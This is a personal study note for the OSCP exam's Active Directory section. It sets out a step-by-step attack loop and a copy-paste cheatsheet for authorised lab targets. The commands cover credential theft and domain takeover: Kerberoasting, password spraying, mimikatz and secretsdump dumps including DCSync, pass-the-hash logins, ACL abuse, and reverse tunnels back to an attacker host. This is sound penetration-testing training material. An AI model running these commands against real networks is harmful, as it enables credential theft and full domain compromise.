---
tags:
  - oscp
  - active-directory
  - playbook
  - cheatsheet
aliases:
  - AD Playbook
  - OSCP AD
created: 2026-11-26
---

# OSCP Active Directory — Playbook & Cheatsheet

> [!abstract] How to use this note
> **Top half = the Playbook** (the *what to do and why*, in order). Read this first, understand the loop, then follow it top-to-bottom on the exam.
> **Bottom half = the Cheatsheet** (dense copy-paste commands). Use it as a lookup once you know *which* attack you're reaching for.
> If you only memorise one thing, memorise the **[[#2. The AD Attack Loop]]**.

---

## 1. The mental model (read this even if you skip everything else)

Active Directory (AD) is just Microsoft's system for managing users, computers and permissions across a company's Windows network. One server — the **Domain Controller (DC)** — holds every account and every password hash. **Own the DC and you own the domain.**

The OSCP exam hands you a **low-privilege username and password** ("assumed breach"). You are not breaking in from zero. Your entire job is:

> [!important] The one sentence that explains the whole AD set
> **Use the credentials you have to find *more* credentials, use those to reach *more* machines, and repeat until one of those credentials is a Domain Admin — then dump the DC.**

Almost every OSCP AD box is solved by **credential reuse** (the same password works somewhere it shouldn't) and **misconfigured permissions**. It is rarely a fancy 0-day exploit. When you feel stuck, the answer is usually: *"I already have a credential I haven't tried in the right place yet."*

### The three machines & scoring
- **Client 1** (often where your given creds land first) → **10 pts**
- **Client 2** (reached by reusing creds / pivoting) → **10 pts**
- **Domain Controller** → **20 pts** (this is "domain compromise")

Total **40 pts**. You need **70/100** to pass the exam. **Partial credit now applies** inside the AD set, so popping even one client earns points — getting stuck halfway is no longer a zero.

> [!note] Pivoting *may* be required
> You might have to route your traffic *through* Client 1 to even see the DC. Don't panic if a host seems unreachable — see [[#8. Lateral movement — logging into a host]] and [[#11. Pivoting (when you can't reach a host directly)]].

---

## 2. The AD Attack Loop

This is the heartbeat of the whole set. You run this loop on **every** credential and **every** machine you get. Tape it to your monitor.

> [!example] The Loop
> 1. **I have a credential** (user+pass, user+NTLM hash, or a Kerberos ticket).
> 2. **Enumerate the domain** with it → users, groups, shares, computers. *(§4)*
> 3. **Run BloodHound** → let the graph show me the shortest path to Domain Admin. *(§5)*
> 4. **Harvest more credentials**:
>    - Kerberoast / AS-REP roast *(§6)*
>    - Password-spray what I already know *(§6)*
>    - Read shares, configs, GPP, PowerShell history *(§7)*
>    - If I'm admin on a box → dump SAM / LSASS *(§7)*
> 5. **Spray every credential I own against every host** → find where I'm admin. *(§4 sweep)*
> 6. **Admin on a new box?** → log in *(§8)* → go back to step 4.
> 7. **Path to Domain Admin / DC?** → escalate & dump the DC *(§9)*. **Done.**

If a step gives nothing, move to the next — **never hammer one technique for an hour.** The loop always has another branch.

---

## 3. Phase 0 — Setup (do this *before* exam day)

> [!tip] Kali one-time prep
> Install these and use each at least once in practice. Most ship with modern Kali.

```bash
sudo apt install -y netexec impacket-scripts bloodhound neo4j \
     evil-winrm enum4linux-ng kerbrute ldap-utils freerdp2-x11 \
     seclists john hashcat proxychains4 responder
pipx install bloodhound            # provides bloodhound-python (runs from Kali)
# Pivoting: grab ligolo-ng (agent.exe + proxy) from github.com/nicocha30/ligolo-ng
```

> [!note] `netexec` = `nxc` (old name: crackmapexec / cme)
> Anywhere a guide says `crackmapexec`, type `nxc`.

**Set variables once per target** so everything below is copy-paste:

```bash
export DC_IP=10.10.x.x            # domain controller IP
export DOMAIN=corp.com            # domain FQDN (BloodHound needs this exact)
export DCHOST=dc01.corp.com       # DC hostname
export USER=given.user            # the creds the exam gave you
export PASS='GivenPassword1'
```

> [!warning] Add hostnames to /etc/hosts immediately
> Kerberos attacks (Kerberoast, AS-REP, psexec-with-ticket) **fail against a bare IP** — they need the hostname. The moment you learn names:
> ```bash
> echo "10.10.x.x  dc01.corp.com dc01 corp.com" | sudo tee -a /etc/hosts
> ```

---

## 4. Phase 1 — Enumerate with the creds you were given

Prove the creds work, then map everything.

```bash
nxc smb $DC_IP -u $USER -p $PASS                 # validate creds
nxc smb $DC_IP -u $USER -p $PASS --users         # all domain users -> users.txt
nxc smb $DC_IP -u $USER -p $PASS --groups        # who is in 'Domain Admins'?
nxc smb $DC_IP -u $USER -p $PASS --shares        # readable shares = free loot
nxc smb $DC_IP -u $USER -p $PASS --pass-pol      # lockout policy (READ BEFORE SPRAYING)
```

> [!danger] Read the lockout policy before spraying
> `--pass-pol` shows the lockout threshold. If it's "5 bad attempts → locked", a sloppy spray can lock every account and cost you hours. If lockout is disabled, spray freely.

Save the user list (you'll reuse it constantly):

```bash
nxc smb $DC_IP -u $USER -p $PASS --users | awk '{print $5}' | grep -v '\[' > users.txt
```

**The sweep — your most valuable command.** Put all AD host IPs in `targets.txt`, then throw every credential you own at them. **`(Pwn3d!)` = you're admin there.**

```bash
nxc smb targets.txt -u $USER -p $PASS --continue-on-success
```

Re-run this sweep **every time you learn a new credential** — this is how you discover lateral movement.

Deeper enum if you want more:
```bash
enum4linux-ng -A -u $USER -p $PASS $DC_IP
ldapsearch -x -H ldap://$DC_IP -D "$USER@$DOMAIN" -w $PASS -b "dc=corp,dc=com"
```

---

## 5. Phase 2 — BloodHound (let the map do the thinking)

BloodHound collects every AD relationship and literally draws you the path: *"to become Domain Admin, do X then Y."* For a beginner it's the most important tool — it tells you the route instead of you guessing.

```bash
bloodhound-python -u $USER -p $PASS -d $DOMAIN -ns $DC_IP -c all --zip
```

Start the app (`sudo neo4j console` in one terminal, `bloodhound` in another), drag the `.zip` in, then:

1. Find your user → right-click → **Mark User as Owned**.
2. Run the built-in queries:
   - **Shortest Paths to Domain Admins**
   - **Shortest Paths from Owned Principals**
   - **Find Kerberoastable Accounts**
   - **Find AS-REP Roastable Users**
3. Click any edge (arrow) → the **Help tab gives you the exact exploit commands** for that relationship (GenericAll, WriteDACL, ForceChangePassword…). See [[#10. Abusing BloodHound ACL edges]].

> [!tip] If BloodHound/Kerberos errors about time/skew
> `sudo ntpdate $DC_IP` (or `sudo rdate -n $DC_IP`) to sync your clock to the DC.

---

## 6. Phase 3 — Harvest more credentials (no admin required)

All three work with just your low-priv creds. Do all three.

### 6a. Kerberoasting — crack service-account passwords
Any domain user can request the password hash of an account that runs a service. Service accounts often have weak, never-expiring passwords and high privilege → crack offline → big win.
```bash
impacket-GetUserSPNs $DOMAIN/$USER:$PASS -dc-ip $DC_IP -request -outputfile kerb.hash
hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt
```

### 6b. AS-REP Roasting — grab hashes needing no password
Accounts with "Kerberos pre-auth not required" leak a crackable hash to anyone.
```bash
impacket-GetNPUsers $DOMAIN/ -dc-ip $DC_IP -usersfile users.txt -no-pass -outputfile asrep.hash
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
```

### 6c. Password spraying — one password vs everyone
The exam's whole theme is **password reuse**. Cracked or found a password? Try it against *every* user.
```bash
nxc smb $DC_IP -u users.txt -p 'Cracked_Password1' --continue-on-success   # mind lockout!
kerbrute passwordspray -d $DOMAIN --dc $DC_IP users.txt 'Cracked_Password1'
```
> [!note] Patterns worth trying
> `SeasonYear!` (`Autumn2026!`), `Company123!`, username-as-password, and every password you've cracked — against **all** accounts.

---

## 7. Phase 4 — Loot a machine once you're on it

Squeeze every host for credentials before moving on.

### As a normal user on the box
```powershell
# PowerShell history — people paste passwords into it
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cmdkey /list                              # saved creds -> runas /savecred
findstr /si password *.txt *.xml *.config *.ini   # grep configs
```
Also check: **GPP** `Groups.xml` on the SYSVOL share (`cpassword` → `gpp-decrypt`), `unattend.xml`, `web.config`, DB connection strings.

### As admin / SYSTEM on the box → dump the secrets
```bash
# From Kali, if you have local-admin creds on the target:
impacket-secretsdump $DOMAIN/$USER:$PASS@$TARGET          # dumps SAM + cached + LSA
impacket-secretsdump $DOMAIN/$USER@$TARGET -hashes :NTLM  # same, pass-the-hash
```
```powershell
# Or on the box itself (mimikatz):
privilege::debug
sekurlsa::logonpasswords      # plaintext/NTLM of logged-in users  <-- gold
lsadump::sam                  # local account hashes
```
Every hash/password you pull → add to your creds list → **re-run the §4 sweep**.

---

## 8. Phase 5 — Lateral movement (logging into a host)

Once a credential shows `(Pwn3d!)` on a host (or you just have valid creds for it), get a shell. Try in this order:

```bash
# WinRM (cleanest shell) — needs the user in 'Remote Management Users'
evil-winrm -i $TARGET -u $USER -p $PASS
evil-winrm -i $TARGET -u $USER -H $NTLM          # pass-the-hash

# Impacket exec methods (need local admin) — try psexec, then wmiexec, then smbexec
impacket-psexec  $DOMAIN/$USER:$PASS@$TARGET
impacket-wmiexec $DOMAIN/$USER:$PASS@$TARGET      # quieter, often works when psexec fails
impacket-psexec  $DOMAIN/$USER@$TARGET -hashes :$NTLM   # pass-the-hash

# RDP (great for GUI apps / seeing the desktop)
xfreerdp /u:$USER /p:$PASS /v:$TARGET /cert:ignore /dynamic-resolution
```

> [!tip] Which one do I use?
> - Just want to read files / grab proof → **evil-winrm** or **wmiexec**.
> - Need a stable SYSTEM shell → **psexec** (loudest but reliable).
> - Tool needs a GUI, or you want to poke around visually → **RDP**.
> If one fails, try the next — they use different Windows services.

> [!note] Find proof files
> - Low-priv flag (standalone boxes): `C:\Users\<user>\Desktop\local.txt`
> - Root/SYSTEM & AD flags: `C:\Users\Administrator\Desktop\proof.txt`
> Screenshot `type proof.txt` **with `ipconfig` / `whoami` visible** — the report needs it.

---

## 9. Phase 6 — Domain takeover (owning the DC)

Once you hold **Domain Admin** (or equivalent) credentials:

```bash
# DCSync — pull EVERY hash in the domain, including the Administrator & krbtgt
impacket-secretsdump $DOMAIN/$DA_USER:$DA_PASS@$DC_IP
impacket-secretsdump $DOMAIN/$DA_USER@$DC_IP -hashes :$DA_NTLM -just-dc-ntlm

# Then log into the DC with the Administrator hash (pass-the-hash) and grab proof.txt
impacket-psexec $DOMAIN/Administrator@$DC_IP -hashes :<admin_ntlm>
evil-winrm -i $DC_IP -u Administrator -H <admin_ntlm>
```

That's the full 40 points. Grab `proof.txt` on the DC, screenshot it, move to your standalone boxes.

> [!info] "Domain Admin" isn't the only way in
> Accounts with **replication rights** (DCSync), or membership in **Enterprise/Domain Admins**, or local admin on the DC, all get you there. BloodHound will tell you which account you need.

---

## 10. Abusing BloodHound ACL edges

BloodHound often shows your owned user has a dangerous *permission* over another object. The most common exam-relevant ones:

| Edge (permission) | What it lets you do | Quick abuse |
|---|---|---|
| **ForceChangePassword** | Reset a target user's password | `net rpc password "victim" "NewPass1!" -U "$DOMAIN"/"$USER"%"$PASS" -S $DC_IP` |
| **GenericAll / GenericWrite** on a *user* | Full control → targeted Kerberoast or reset pw | set an SPN then Kerberoast, or reset password |
| **GenericAll / AddMember** on a *group* | Add yourself to the group (e.g. a privileged one) | `net rpc group addmem "GroupName" "$USER" -U ...` |
| **GenericAll** on a *computer* | RBCD / resource-based takeover | follow BloodHound Help tab |
| **WriteDACL** on the *domain* | Grant yourself DCSync, then dump the DC | `impacket-dacledit` → then secretsdump |

> [!tip] You don't need to memorise these
> Click the edge in BloodHound → **Help → Abuse Info** gives the exact commands. Your job is to *recognise* that an edge = a step toward DA.

---

## 11. Pivoting (when you can't reach a host directly)

If Client 2 or the DC won't respond but Client 1 can see them, tunnel through Client 1. **ligolo-ng** is the beginner-friendly option:

```bash
# On Kali (proxy side):
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert

# Upload agent.exe to the compromised Client 1 and run it pointing back to Kali:
agent.exe -connect <KALI_IP>:11601 -ignore-cert

# Back in the ligolo proxy console:
session        # pick the agent
start          # then add a route to the internal subnet:
# (new terminal) sudo ip route add 10.10.20.0/24 dev ligolo
```
Now your Kali tools (`nxc`, `impacket`, `evil-winrm`) reach the internal network as if local.

> [!note] Simpler fallback: proxychains + chisel
> `chisel server -p 8000 --reverse` on Kali, `chisel client <KALI>:8000 R:socks` on the target, then prefix tools with `proxychains4`.

---

## 12. AD CS (certificate attacks) — know it exists

Some domains have **Active Directory Certificate Services** misconfigured so you can request a certificate *as the Administrator*. If normal paths dry up, run:

```bash
certipy-ad find -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -vulnerable -stdout
```
If it flags **ESC1** (or similar), Certipy can mint a cert for a Domain Admin and hand you their hash. Don't rabbit-hole here as a beginner — try the credential-reuse path first; reach for Certipy only when BloodHound + roasting + spraying are exhausted.

---

# ──────────  CHEATSHEET  ──────────

> [!quote] Copy-paste reference. Set your `$` variables (§3) first.

### Validate / enumerate
```bash
nxc smb $DC_IP -u $USER -p $PASS
nxc smb $DC_IP -u $USER -p $PASS --users --groups --shares --pass-pol
nxc smb targets.txt -u $USER -p $PASS --continue-on-success      # sweep (Pwn3d!=admin)
nxc smb targets.txt -u $USER -H $NTLM --continue-on-success      # sweep with hash
enum4linux-ng -A -u $USER -p $PASS $DC_IP
```

### BloodHound
```bash
bloodhound-python -u $USER -p $PASS -d $DOMAIN -ns $DC_IP -c all --zip
sudo neo4j console   # terminal 1
bloodhound           # terminal 2
```

### Roasting + spraying
```bash
impacket-GetUserSPNs $DOMAIN/$USER:$PASS -dc-ip $DC_IP -request -outputfile kerb.hash
hashcat -m 13100 kerb.hash rockyou.txt
impacket-GetNPUsers $DOMAIN/ -dc-ip $DC_IP -usersfile users.txt -no-pass -outputfile asrep.hash
hashcat -m 18200 asrep.hash rockyou.txt
nxc smb $DC_IP -u users.txt -p 'Password1' --continue-on-success
kerbrute passwordspray -d $DOMAIN --dc $DC_IP users.txt 'Password1'
```

### Get a shell
```bash
evil-winrm   -i $TARGET -u $USER -p $PASS
evil-winrm   -i $TARGET -u $USER -H $NTLM
impacket-psexec  $DOMAIN/$USER:$PASS@$TARGET
impacket-wmiexec $DOMAIN/$USER:$PASS@$TARGET
impacket-psexec  $DOMAIN/$USER@$TARGET -hashes :$NTLM
xfreerdp /u:$USER /p:$PASS /v:$TARGET /cert:ignore /dynamic-resolution
```

### Dump creds
```bash
impacket-secretsdump $DOMAIN/$USER:$PASS@$TARGET
impacket-secretsdump $DOMAIN/$USER@$TARGET -hashes :$NTLM
# mimikatz on-box:  privilege::debug  sekurlsa::logonpasswords  lsadump::sam
```

### DCSync / own the domain
```bash
impacket-secretsdump $DOMAIN/$DA_USER:$DA_PASS@$DC_IP -just-dc-ntlm
impacket-psexec $DOMAIN/Administrator@$DC_IP -hashes :<admin_ntlm>
```

### Hashcat modes you'll use
| Hash | Mode |
|---|---|
| Kerberoast (TGS) | `13100` |
| AS-REP | `18200` |
| NTLM | `1000` |
| NetNTLMv2 (Responder) | `5600` |

---

# ──────────  EXAM-DAY STRATEGY  ──────────

> [!success] The order to work the AD set
> 1. `nxc` validate given creds → `--users --groups --shares --pass-pol`.
> 2. Launch `bloodhound-python`, import, **mark owned**, run "Shortest Path to DA".
> 3. Kerberoast + AS-REP roast → send hashes to `hashcat` (let it run in the background).
> 4. **Sweep** every cred vs all 3 hosts (`nxc ... targets.txt`).
> 5. Any `(Pwn3d!)` → log in → **loot** (§7) → add creds → sweep again.
> 6. Follow BloodHound's path, using ACL abuses (§10) as needed.
> 7. Domain Admin reached → **DCSync** → psexec the DC → `proof.txt`.
> 8. Screenshot every `local.txt`/`proof.txt` with `whoami` + `ipconfig` showing.

> [!failure] "I'm stuck" checklist — run through this before panicking
> - [ ] Did I try **every** credential against **every** host? (the #1 miss)
> - [ ] Did I check **readable shares** on each host? (SYSVOL, custom shares)
> - [ ] Did I run BloodHound with **`-c all`** and mark my user owned?
> - [ ] Did I **Kerberoast and AS-REP** roast?
> - [ ] Is it **clock skew**? (`ntpdate $DC_IP`) — breaks Kerberos silently.
> - [ ] Am I using the **hostname** (not IP) for Kerberos stuff? (`/etc/hosts`)
> - [ ] Did I loot **PowerShell history / cmdkey / configs** on boxes I'm on?
> - [ ] Do I need to **pivot** to even reach the host? (§11)
> - [ ] Did I run **local privesc** (winPEAS, `whoami /priv` → PrintSpoofer/GodPotato)?

> [!warning] Time & sanity
> - **Take screenshots as you go** — the report needs proof for every point. Losing points to missing screenshots is the saddest way to fail.
> - If an AD host eats >2 hours with no progress, switch to a standalone box, let hashcat keep cracking, and come back fresh.
> - Reboot a target (via the exam panel) if a service seems hung — it's allowed and often fixes weird states.
> - You only need **70 points**. Full AD (40) + one standalone root (20) + one foothold (10) = pass.

---

# ──────────  YOUR 2-WEEK PLAN  ──────────

> [!todo] Week 1 — learn the moves (one concept per day, then drill it)
> - **Day 1:** Read §1–§2 until the Loop is second nature. Set up BloodHound + neo4j, confirm `nxc`, impacket, evil-winrm all run.
> - **Day 2:** Enumeration — `nxc` everything, enum4linux-ng, shares. Pull a user list.
> - **Day 3:** BloodHound deep-dive. Learn to read paths and the Abuse Info tab.
> - **Day 4:** Kerberoasting + AS-REP roasting + cracking with hashcat.
> - **Day 5:** Password spraying + the credential-reuse mindset. Lateral movement (evil-winrm, psexec, wmiexec, pass-the-hash).
> - **Day 6:** Looting hosts (mimikatz, secretsdump, GPP, PS history) + Windows local privesc (winPEAS, Potato attacks).
> - **Day 7:** Pivoting with ligolo-ng. DCSync to finish a domain.

> [!todo] Week 2 — chain it end-to-end (this is what actually makes it click)
> - **Days 8–12:** Do **full AD chains** start-to-finish. Best practice targets:
>   - HTB **Pro Labs / Dante**, or the boxes: **Forest, Sauna, Active, Blackfield, Cascade, Support, Timelapse** (assumed-breach style AD).
>   - **PEN-200 Challenge Labs** (Medtech / Relia / Zeus) — these are the closest thing to the exam; attack every AD set.
>   - Any "**OSCP-like AD**" list (TJ Null's list).
>   - Do each **without looking at the walkthrough first**; only peek when truly stuck, then redo it cleanly from memory.
> - **Day 13:** Build your own copy of this cheatsheet from memory. Gaps you can't fill = what to review.
> - **Day 14:** Light review, fix your tooling, sleep. Don't cram new techniques the night before.

> [!tip] The single highest-value habit
> Every time you finish a practice chain, write down the **one command or idea that unblocked you** into this note. By exam day your cheatsheet is *yours*, and the exam AD set will feel like a box you've already done.

---

### Related notes
- [[OSCP Preperation]]
- [[Notes Creation]]
